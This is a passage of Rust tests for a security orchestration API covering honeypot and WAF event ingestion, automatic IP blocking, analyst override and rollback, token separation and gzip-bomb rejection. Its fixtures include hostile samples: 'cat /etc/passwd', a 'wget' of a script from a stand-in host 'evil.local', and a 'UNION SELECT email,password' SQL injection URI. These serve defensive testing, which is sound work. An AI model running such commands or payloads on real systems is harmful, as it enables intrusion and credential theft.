            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::AutoExecute
        );

        let override_req = HitlOverrideRequest {
            event_id: "evt-api-rollback-01".to_string(),
            new_verdict: "FALSE_POSITIVE".to_string(),
            note: "Approved redteam drill".to_string(),
            rollback_ip: Some("198.51.100.99".to_string()),
        };
        let hitl_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/hitl/override")
                    .header("authorization", ADMIN_AUTH)
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&override_req).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(hitl_resp.status(), StatusCode::OK);
        let hitl_body = hitl_resp.into_body().collect().await.unwrap().to_bytes();
        let hitl_json: serde_json::Value = serde_json::from_slice(&hitl_body).unwrap();
        assert_eq!(hitl_json["rollback"]["was_blocked"], true);
        assert_eq!(hitl_json["rollback"]["still_blocked_after_rollback"], false);

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .header("authorization", ADMIN_AUTH)
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        let block_body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let block_json: serde_json::Value = serde_json::from_slice(&block_body).unwrap();
        assert_eq!(block_json["active_count"], 0);
    }

    #[tokio::test]
    async fn test_api_protected_cidr_downgrades_soar_to_prepare_hitl() {
        let state = make_test_state();
        let internal_cowrie_evt = NormalizedSecurityEvent {
            siem_mitre_ids: Vec::new(),
            event_id: "evt-api-protected-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "10.0.1.55".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-protected-01".to_string(),
                username: Some("admin".to_string()),
                input: Some("cat /etc/passwd".to_string()),
            }),
        };

        let resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("authorization", COWRIE_AUTH)
                    .header("content-type", "application/json")
                    .body(Body::from(
                        serde_json::to_vec(&internal_cowrie_evt).unwrap(),
                    ))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&body).unwrap();
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::PrepareHitl
        );

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .header("authorization", ADMIN_AUTH)
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        let block_body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let block_json: serde_json::Value = serde_json::from_slice(&block_body).unwrap();
        assert_eq!(block_json["active_count"], 0);
    }

    /// Gửi request tới router và trả về (status, JSON body).
    async fn send(
        state: &Arc<AppState>,
        method: &str,
        uri: &str,
        headers: &[(&str, &str)],
        body: Vec<u8>,
    ) -> (StatusCode, serde_json::Value) {
        let mut builder = Request::builder().method(method).uri(uri);
        for (k, v) in headers {
            builder = builder.header(*k, *v);
        }
        let resp = build_router(Arc::clone(state))
            .oneshot(builder.body(Body::from(body)).unwrap())
            .await
            .unwrap();
        let status = resp.status();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(serde_json::Value::Null),
        )
    }

    fn cowrie_json(event_id: &str, src_ip: &str, timestamp: &str) -> serde_json::Value {
        serde_json::json!({
            "event_id": event_id,
            "timestamp": timestamp,
            "host": "COWRIE-HONEYPOT-01",
            "severity": "CRITICAL",
            "payload": {
                "source_type": "CowrieHoneypot",
                "data": {
                    "host": "COWRIE-HONEYPOT-01",
                    "src_ip": src_ip,
                    "eventid": "cowrie.command.input",
                    "session": format!("sess-{event_id}"),
                    "username": "root",
                    "input": "wget http://evil.local/bot.sh"
                }
            }
        })
    }

    async fn ingest_as_sensor(state: &Arc<AppState>, body: serde_json::Value) -> StatusCode {
        let headers = [
            ("authorization", COWRIE_AUTH),
            ("content-type", "application/json"),
        ];
        send(
            state,
            "POST",
            "/api/v1/ingest",
            &headers,
            serde_json::to_vec(&body).unwrap(),
        )
        .await
        .0
    }

    async fn override_as_admin(
        state: &Arc<AppState>,
        event_id: &str,
        rollback_ip: &str,
    ) -> (StatusCode, serde_json::Value) {
        let req = HitlOverrideRequest {
            event_id: event_id.to_string(),
            new_verdict: "FALSE_POSITIVE".to_string(),
            note: "test".to_string(),
            rollback_ip: Some(rollback_ip.to_string()),
        };
        let headers = [
            ("authorization", ADMIN_AUTH),
            ("content-type", "application/json"),
        ];
        send(
            state,
            "POST",
            "/api/v1/hitl/override",
            &headers,
            serde_json::to_vec(&req).unwrap(),
        )
        .await
    }

    #[tokio::test]
    async fn test_api_requires_tokens_and_separates_sensor_from_admin() {
        let state = make_test_state();
        let evt = serde_json::to_vec(&cowrie_json(
            "evt-auth",
            "198.51.100.99",
            &Utc::now().to_rfc3339(),
        ))
        .unwrap();
        let json = ("content-type", "application/json");

        let (status, _) = send(&state, "POST", "/api/v1/ingest", &[json], evt.clone()).await;
        assert_eq!(
            status,
            StatusCode::UNAUTHORIZED,
            "Ingest không token phải bị từ chối"
        );

        let (status, _) = send(
            &state,
            "POST",
            "/api/v1/ingest",
            &[("authorization", ADMIN_AUTH), json],
            evt.clone(),
        )
        .await;
        assert_eq!(
            status,
            StatusCode::UNAUTHORIZED,
            "Admin không gửi telemetry"
        );

        let sensor = ("authorization", COWRIE_AUTH);
        for (method, uri) in [
            ("GET", "/api/v1/soar/blocklist"),
            ("GET", "/api/v1/stats"),
            ("POST", "/api/v1/hitl/override"),
            ("POST", "/api/v1/policies/reload"),
        ] {
            let (status, _) = send(&state, method, uri, &[sensor, json], Vec::new()).await;
            assert_eq!(
                status,
                StatusCode::UNAUTHORIZED,
                "Sensor token không được gọi {uri}"
            );
        }

        // /health và /metrics vẫn mở cho Prometheus
        assert_eq!(
            send(&state, "GET", "/health", &[], Vec::new()).await.0,
            StatusCode::OK
        );
        assert_eq!(
            send(&state, "GET", "/metrics", &[], Vec::new()).await.0,
            StatusCode::OK
        );
    }

    #[tokio::test]
    async fn test_api_rejects_cross_site_text_plain_post() {
        // Trình duyệt chỉ gửi được "simple request" text/plain không kèm Authorization;
        // kể cả khi có token, text/plain vẫn bị 415.
        let state = make_test_state();
        let evt = serde_json::to_vec(&cowrie_json(
            "evt-ct",
            "198.51.100.99",
            &Utc::now().to_rfc3339(),
        ))
        .unwrap();
        let headers = [
            ("authorization", COWRIE_AUTH),
            ("content-type", "text/plain"),
        ];
        let (status, _) = send(&state, "POST", "/api/v1/ingest", &headers, evt).await;
        assert_eq!(status, StatusCode::UNSUPPORTED_MEDIA_TYPE);

        let headers = [
            ("authorization", ADMIN_AUTH),
            ("content-type", "text/plain"),
        ];
        let (status, _) = send(
            &state,
            "POST",
            "/api/v1/policies/reload",
            &headers,
            b"version: x".to_vec(),
        )
        .await;
        assert_eq!(status, StatusCode::UNSUPPORTED_MEDIA_TYPE);
    }

    #[tokio::test]
    async fn test_api_hitl_rollback_must_match_the_blocking_event() {
        let state = make_test_state();
        let now = Utc::now().to_rfc3339();
        assert_eq!(
            ingest_as_sensor(&state, cowrie_json("evt-block-a", "198.51.100.77", &now)).await,
            StatusCode::OK
        );

        // event_id bịa đặt: không có lệnh chặn nào thuộc về nó -> 409, IP vẫn bị chặn
        let (status, _) = override_as_admin(&state, "evt-fabricated", "198.51.100.77").await;
        assert_eq!(status, StatusCode::CONFLICT);
        // IP chưa từng bị chặn -> 404
        let (status, _) = override_as_admin(&state, "evt-block-a", "198.51.100.200").await;
        assert_eq!(status, StatusCode::NOT_FOUND);
        assert!(state.soar_blocklist.is_blocked("198.51.100.77", Utc::now()));

        // Đúng event đã gây ra lệnh chặn -> gỡ được, và audit ghi lại rollback_ip
        let (status, body) = override_as_admin(&state, "evt-block-a", "198.51.100.77").await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(body["rollback"]["still_blocked_after_rollback"], false);
        let rows = state.audit_store.fetch_all().unwrap();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].tier_resolved, "tsro_auto_execute");
        assert_eq!(rows[0].analyst_override.as_deref(), Some("FALSE_POSITIVE"));
        assert!(rows[0]
            .analyst_note
            .as_deref()
            .unwrap()
            .contains("rollback_ip=198.51.100.77"));
    }

    #[tokio::test]
    async fn test_api_future_timestamp_cannot_purge_active_blocks() {
        let state = make_test_state();
        let now = Utc::now().to_rfc3339();
        assert_eq!(
            ingest_as_sensor(&state, cowrie_json("evt-real", "198.51.100.11", &now)).await,
            StatusCode::OK
        );
        assert_eq!(
            ingest_as_sensor(
                &state,
                cowrie_json("evt-future", "198.51.100.12", "2099-12-31T23:59:59Z")
            )
            .await,
            StatusCode::OK
        );
        let active = state.soar_blocklist.active_blocks(Utc::now());
        assert_eq!(active.len(), 2, "Block cũ phải còn nguyên");
        for entry in active {
            assert!(
                entry.expires_at <= Utc::now() + Duration::seconds(3600),
                "TTL theo đồng hồ server"
            );
        }
    }

    #[tokio::test]
    async fn test_worker_drains_queue_and_keeps_auto_block_audit_row() {
        let state = make_test_state();
        let now = Utc::now().to_rfc3339();
        // 1) Cowrie từ dmz -> AUTO_EXECUTE + dòng audit tsro_auto_execute
        assert_eq!(
            ingest_as_sensor(&state, cowrie_json("evt-w-cowrie", "198.51.100.99", &now)).await,
            StatusCode::OK
        );
        // 2) Đăng nhập bình thường, không khớp Sigma -> vào queue nhưng không ghi audit
        assert_eq!(
            ingest_bridge_json(&state, wazuh_logon_on_erp(&[]))
                .await
                .sensor,
            "wazuh_bridge"
        );
        assert_eq!(state.queue.len(), 2);

        let stats = crate::ingest::worker::drain_queue_once(&state, 100);
        assert_eq!(stats.processed, 2);
        assert!(state.queue.is_empty(), "Worker phải xả hết queue");

        let rows = state.audit_store.fetch_all().unwrap();
        assert_eq!(rows.len(), 1, "Chỉ alert có bằng chứng mới được ghi audit");
        assert_eq!(rows[0].event_id, "evt-w-cowrie");
        assert_eq!(
            rows[0].tier_resolved, "tsro_auto_execute",
            "Worker không được ghi đè dòng audit của lệnh chặn"
        );
    }

    #[tokio::test]
    async fn test_api_rejects_gzip_bomb_and_oversized_batch() {
        let state = make_test_state();
        let headers = [
            ("authorization", COWRIE_AUTH),
            ("content-type", "application/json"),
            ("content-encoding", "gzip"),
        ];
        // ~20 MiB khoảng trắng nén còn vài chục KiB
        let mut encoder = GzEncoder::new(Vec::new(), Compression::best());
        encoder.write_all(&vec![b' '; 20 * 1024 * 1024]).unwrap();
        let bomb = encoder.finish().unwrap();
        assert!(bomb.len() < 100 * 1024);
        let (status, _) = send(&state, "POST", "/api/v1/ingest", &headers, bomb).await;
        assert_eq!(status, StatusCode::PAYLOAD_TOO_LARGE);

        let too_many: Vec<serde_json::Value> = (0..MAX_EVENTS_PER_BATCH + 1)
            .map(|i| serde_json::json!({ "i": i }))
            .collect();
        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder
            .write_all(&serde_json::to_vec(&too_many).unwrap())
            .unwrap();
        let (status, _) = send(
            &state,
            "POST",
            "/api/v1/ingest",
            &headers,
            encoder.finish().unwrap(),
        )
        .await;
        assert_eq!(status, StatusCode::PAYLOAD_TOO_LARGE);
    }

    fn waf_json(event_id: &str, host: &str, src_ip: &str) -> serde_json::Value {
        serde_json::json!({
            "event_id": event_id,
            "timestamp": Utc::now().to_rfc3339(),
            "host": host,
            "severity": "HIGH",
            "payload": {
                "source_type": "WafNginxEvent",
                "data": {
                    "host": host,
                    "src_ip": src_ip,
                    "method": "GET",
                    "uri": "/rest/products/search?q=UNION%20SELECT%20email,password",
                    "status": 200,
                    "user_agent": "curl/8.5",
                    "blocked_by_waf": false
                }
            }
        })
    }

    async fn ingest_status_as(
        state: &Arc<AppState>,
        auth: &str,
        body: serde_json::Value,
    ) -> StatusCode {
        let headers = [
            ("authorization", auth),
            ("content-type", "application/json"),
        ];
        send(
            state,
            "POST",
            "/api/v1/ingest",
            &headers,
            serde_json::to_vec(&body).unwrap(),
        )
        .await
        .0
    }

    #[tokio::test]
    async fn test_api_sensor_cannot_send_another_sensors_payload() {
        // Token của WAF shipper gửi sự kiện Cowrie (để được coi là zero-FP) -> 403, không chặn ai
        let state = make_test_state();
        let forged = cowrie_json("evt-forged", "198.51.100.66", &Utc::now().to_rfc3339());
        assert_eq!(
            ingest_status_as(&state, WAF_AUTH, forged).await,
            StatusCode::FORBIDDEN
        );
        let waf = waf_json("evt-waf-as-cowrie", "EDGE-WAF-01", "198.51.100.67");
        assert_eq!(
            ingest_status_as(&state, COWRIE_AUTH, waf).await,
            StatusCode::FORBIDDEN
        );
        assert!(state.soar_blocklist.active_blocks(Utc::now()).is_empty());
        assert_eq!(
            state.deduplicator.total_received(),
            0,
            "Batch bị từ chối trước khi xử lý"
        );
    }

    #[tokio::test]
    async fn test_api_cowrie_relayed_by_wazuh_is_not_zero_fp() {
        // Cùng payload Cowrie, cùng IP public: qua token Wazuh thì chỉ PREPARE_HITL
        let state = make_test_state();
        let relayed = cowrie_json("evt-relayed", "198.51.100.68", &Utc::now().to_rfc3339());
        let parsed = ingest_bridge_json(&state, relayed).await;
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::PrepareHitl
        );
        assert!(!state.soar_blocklist.is_blocked("198.51.100.68", Utc::now()));

        let direct = cowrie_json("evt-direct", "198.51.100.69", &Utc::now().to_rfc3339());
        let parsed = ingest_json_as(&state, COWRIE_AUTH, direct).await;
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::AutoExecute
        );
        assert_eq!(parsed.sensor, "cowrie_shipper");
    }

    #[tokio::test]
    async fn test_api_relayed_events_never_auto_execute() {
        // WAF SQLi trên crown jewel (PIR-001, risk 40) đủ mở khóa AUTO_EXECUTE...
        let state = make_test_state();
        let from_waf = waf_json("evt-waf-direct", "WEB-PROD-01", "203.0.113.50");
        let parsed = ingest_json_as(&state, WAF_AUTH, from_waf).await;
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::AutoExecute
        );

        // ...nhưng cùng sự kiện do Wazuh chuyển tiếp thì bị hạ về PREPARE_HITL
        let from_wazuh = waf_json("evt-waf-relayed", "WEB-PROD-01", "203.0.113.51");
        let parsed = ingest_bridge_json(&state, from_wazuh).await;
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::PrepareHitl
        );
        assert!(parsed.authority_decisions[0]
            .reason
            .contains("wazuh_bridge"));
        assert!(!state.soar_blocklist.is_blocked("203.0.113.51", Utc::now()));
    }

    /// Gửi 1 sự kiện JSON giống hệt payload của bridge `configs/wazuh/custom-eldreda.py`.
    async fn ingest_bridge_json(state: &Arc<AppState>, body: serde_json::Value) -> IngestResponse {
        ingest_json_as(state, WAZUH_AUTH, body).await
    }

    async fn ingest_json_as(
        state: &Arc<AppState>,
        auth: &str,
        body: serde_json::Value,
    ) -> IngestResponse {
        let resp = build_router(Arc::clone(state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("authorization", auth)
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&body).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        serde_json::from_slice(&bytes).unwrap()
    }

    fn wazuh_logon_on_erp(siem_mitre_ids: &[&str]) -> serde_json::Value {
        serde_json::json!({
            "event_id": "wazuh-1-c02-test",
            "timestamp": Utc::now().to_rfc3339(),
            "host": "APP-ERP-01",
            "severity": "CRITICAL",
            "siem_mitre_ids": siem_mitre_ids,
            "payload": {
                "source_type": "WindowsSecurity",
                "data": {
                    "host": "APP-ERP-01",
                    "event_id": 4624,
                    "target_user": "CORP\\adm_tuan",
                    "src_ip": "10.0.10.29",
                    "logon_type": 3
                }
            }
        })
    }

    #[tokio::test]
    async fn test_api_critical_wazuh_alert_without_sigma_match_is_p1_not_p2() {
        // APP-ERP-01 không phải crown jewel, không trúng Sigma: alert Wazuh level >= 12 phải ở P1High
        let state = make_test_state();
        let parsed = ingest_bridge_json(&state, wazuh_logon_on_erp(&[])).await;
        assert_eq!(parsed.sigma_hits, 0);
        assert_eq!(state.queue.pop().unwrap().priority, Priority::P1High);
    }

    #[tokio::test]
    async fn test_api_legacy_wazuh_mitre_id_is_normalized_and_elevates_pir_006() {
        // Wazuh 4.9.2 gửi ID cũ T1562.001 -> chuẩn hóa thành T1685 -> PIR-006 nâng P0Critical
        let state = make_test_state();
        let parsed = ingest_bridge_json(&state, wazuh_logon_on_erp(&["T1562.001"])).await;
        assert_eq!(parsed.sigma_hits, 0);
        assert_eq!(state.queue.pop().unwrap().priority, Priority::P0Critical);
    }

    #[tokio::test]
    async fn test_api_siem_mitre_ids_cannot_unlock_auto_execute() {
        // Sensor gửi kèm T1098 (PIR-002, risk 50 >= 40) nhưng Evidence Gate chỉ tin Sigma của Eldreda
        let state = make_test_state();
        let waf_evt = serde_json::json!({
            "event_id": "wazuh-2-waf-test",
            "timestamp": Utc::now().to_rfc3339(),
            "host": "EDGE-WAF-01",
            "severity": "HIGH",
            "siem_mitre_ids": ["T1098"],
            "payload": {
                "source_type": "WafNginxEvent",
                "data": {
                    "host": "EDGE-WAF-01",
                    "src_ip": "203.0.113.50",
                    "method": "GET",
                    "uri": "/rest/products/search?q=UNION%20SELECT%20email,password",
                    "status": 200,
                    "user_agent": "sqlmap/1.8",
                    "blocked_by_waf": false
                }
            }
        });
        let parsed = ingest_json_as(&state, WAF_AUTH, waf_evt).await;
        assert_eq!(parsed.sigma_hits, 1);
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::PrepareHitl
        );
        // Ưu tiên vẫn được nâng nhờ PIR-002 (tag SIEM được phép nâng ưu tiên)
        assert_eq!(state.queue.pop().unwrap().priority, Priority::P0Critical);
    }
}
